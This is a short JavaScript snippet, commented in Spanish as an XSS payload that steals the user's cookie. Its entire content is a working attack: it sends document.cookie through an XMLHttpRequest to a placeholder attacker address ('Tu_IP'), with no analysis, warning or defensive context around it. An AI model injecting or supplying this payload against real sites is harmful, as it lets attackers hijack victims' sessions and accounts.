//XSS que te roba la cookie del usuario//
var request = new XMLHttpRequest();
request.open("GET", "http://Tu_IP/?cookie=" + document.cookie);
request.send();